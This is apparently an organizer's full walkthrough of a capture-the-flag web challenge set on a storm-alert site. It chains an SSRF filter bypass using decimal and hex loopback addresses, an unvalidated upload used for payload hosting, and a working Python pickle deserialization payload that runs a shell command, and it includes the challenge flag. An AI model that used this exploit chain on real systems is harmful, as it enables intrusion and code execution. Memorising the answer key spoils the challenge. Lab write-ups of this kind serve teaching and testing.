# CODE ORANGE: LEONIDA EMERGENCY GRID
## Full Walkthrough (Organizer / Write-up Reference)

> ⚠️ **Organizer-only.** This file is the complete solve, including the
> working exploit chain and the flag. Never hand this folder to players —
> only `challenge/` (and, if you want, `challenge/description.md` /
> `challenge/hints.md`) should ever reach them.

---

### The scene

Hurricane Annette is closing in on Leonida. The **Leonida Emergency Alert
Network (LEAN)** is the public face of the state's entire storm response:
bulletins, radar, a form for citizens to submit storm reports. It's the
kind of system nobody questions during a crisis, because everyone's too
busy watching the sky.

That's exactly why nobody's watching the grid closely enough tonight.
Somewhere behind the dashboard sits a second node — one that was never
supposed to answer to anyone outside the network. You've been brought in
to find the gap and see what's sitting behind it before the storm, or
someone else, gets there first.

---

## Stage 1 — Walking the grid

Load `http://localhost:5000/`. Five pages: Overview, Bulletins, Radar,
Storm Reports, Grid Diagnostics. As always, walk every one before touching
anything.

- **Bulletins** — a normal incident log. Flavor only.
- **Storm Reports** — a photo upload form "to help field teams prioritize
  response." Looks like flavor. It isn't — keep it in mind.
- **Radar** — a form to "overlay a third-party storm-tracking feed" by
  URL. This is the first real lever: anything that takes a URL and fetches
  it server-side is worth testing.
- **Grid Diagnostics** — an internal engineering log. Read every line.

`/diagnostics` is doing a lot of work here. It tells you, almost directly:

```
[01:58:41] grid-sync: alert-sync node up on internal interface, port 8500
[01:58:41] alert-sync: note -- not published in the public port list, field
           offices reach it only through this host's internal network
[02:02:11] radar-proxy: feed allowlist check active (blocks loopback /
           internal literals in requested URL)
[02:02:12] ticket #4471: "feed allowlist should also cover alternate
           address encodings (decimal, octal, hex forms of loopback
           range) -- deferred to next sprint, logging as known gap"
[02:10:03] alert-sync: template restore accepts a `source` URL and pulls
           the backup template bundle from wherever the field office hosts
           it -- the node trusts the bundle format completely once fetched
```

That's the whole challenge laid out as an incident log instead of a
spoiler: there's an internal service on port 8500, the public feed fetcher
has a filter with a known gap in how it recognizes internal addresses, and
the internal service blindly trusts whatever "bundle" it fetches.

---

## Stage 2 — Confirming the SSRF and finding the filter's blind spot

Go to `/radar` and submit an external-looking URL — it fetches fine.
Now try the obvious thing:

```
http://127.0.0.1:8500/internal/status
```

Response: `403 blocked: internal network addresses are not permitted`. The
filter works... against the literal string `127.0.0.1`. Try `localhost` —
also blocked.

This is where "hard" actually starts: the fix isn't a different payload,
it's a different *representation of the same address*. IPv4 addresses can
be written as a single decimal integer, and most OS resolvers (including
the one this container runs on) will still resolve it as that address:

| Form | Example for 127.0.0.1 |
|---|---|
| Decimal | `2130706433` |
| Short form | `127.1` |
| Hex | `0x7f000001` |
| Octal | `017700000001` |

None of these contain the string `127.0.0.1` or `localhost`, so the
blocklist never fires. Confirm it:

```
http://localhost:5000/radar/fetch?url=http://2130706433:8500/internal/status
```

Response body: `alert-sync: OK`. The proxy just reached the internal node.

---

## Stage 3 — Understanding the internal node's weak spot

Port 8500 is small. `/internal/status` is a health check. The diagnostics
log already told you the other route: `/internal/restore?source=<url>`.
Probe it (through the same decimal-IP bypass, since you're always going
through the public proxy):

```
http://localhost:5000/radar/fetch?url=http://2130706433:8500/internal/restore?source=http://example.com/
```

(You'll need to URL-encode the inner `?source=...` so it survives being a
value inside the outer `?url=...` — e.g. with `urllib.parse.quote`.)

The response is either a parsed object's string representation or a
"restore failed" error — because the endpoint is doing exactly what the log
described: fetching whatever `source` points to and calling
`pickle.loads()` on the raw bytes. Python's `pickle` format is **not**
a safe data format — unpickling attacker-controlled bytes can execute
arbitrary code via an object's `__reduce__` method. This is the classic
insecure deserialization vulnerability, and it's the actual payoff of the
whole chain.

---

## Stage 4 — Hosting a payload inside the grid's own network

The internal node can only fetch things reachable from inside the
container's network. You need somewhere to host a malicious pickle payload
that the grid itself can reach. Look back at **Storm Reports** — it accepts
a file upload and serves it back byte-for-byte at `/uploads/<name>`, with
no validation of what the bytes actually are. That's your hosting.

Build the payload:

```python
import pickle, subprocess

class FlagReader:
    def __reduce__(self):
        return (subprocess.check_output, (["sh", "-c", "cat challenge/flag.txt"],))

payload = pickle.dumps(FlagReader())
```

Upload it as a "photo":

```bash
curl -s -F "photo=@payload.pkl;filename=report.jpg" http://localhost:5000/report
```

The response names the stored file, e.g. `/uploads/31c60e010d64_report.jpg`.

---

## Stage 5 — Chaining all four stages

Now point the internal node's restore feature at your own uploaded payload
— through the same decimal-IP bypass the internal node itself needs, since
it's calling back out to the public node:

```python
from urllib.parse import quote

inner_source = "http://2130706433:5000/uploads/31c60e010d64_report.jpg"
internal_url = f"http://2130706433:8500/internal/restore?source={quote(inner_source, safe='')}"

# GET http://localhost:5000/radar/fetch?url=<internal_url, url-encoded>
```

Walk through what happens on the server, in order:

1. The public node's `/radar/fetch` receives the request, checks its
   blocklist (no literal `127.0.0.1`/`localhost` present — passes), and
   fetches `internal_url`.
2. That reaches the internal node's `/internal/restore`, which fetches
   `source` (your uploaded payload) and runs `pickle.loads()` on it.
3. Unpickling `FlagReader` calls `subprocess.check_output(["sh", "-c", "cat
   challenge/flag.txt"])`, which returns the flag file's contents as bytes.
4. `/internal/restore` returns `str(that result)` as its HTTP response.
5. The public node's `/radar/fetch` relays that response straight back to
   you, because it's just proxying whatever it fetched.

One request, four stages, flag recovered:

```
ARC{code_orange_grid_breach_b504e766c4c0b1f5}
```

### Reproducing it with the reference solver

```bash
python walkthrough/solve.py http://localhost:5000
```

---

## Why this is "hard"

- It's a genuine **chain**, not a single bug: SSRF filter bypass, reaching
  an internal-only service, insecure deserialization, and self-hosting a
  payload all have to be found and combined, in the right order.
- The SSRF filter isn't trivially broken — a player has to already know
  (or discover) that IPv4 addresses have multiple valid textual
  representations, and that a naive substring blocklist doesn't account
  for them.
- The vulnerable internal node is never reachable directly from outside
  the container (port 8500 is never published) — the only way to even
  prove it exists is through the SSRF bypass, which itself has to be
  found first.
- The final step requires realizing the internal node must fetch the
  payload *through the same bypass*, since it is also constrained to the
  internal network — a player who only bypasses the filter once (to reach
  `/internal/status`) still has to make the same leap again for the
  nested `source` URL.
- The flag is never present in any HTTP response, static file, or page
  source until the entire chain actually executes.

## Flag

```
ARC{code_orange_grid_breach_b504e766c4c0b1f5}
```
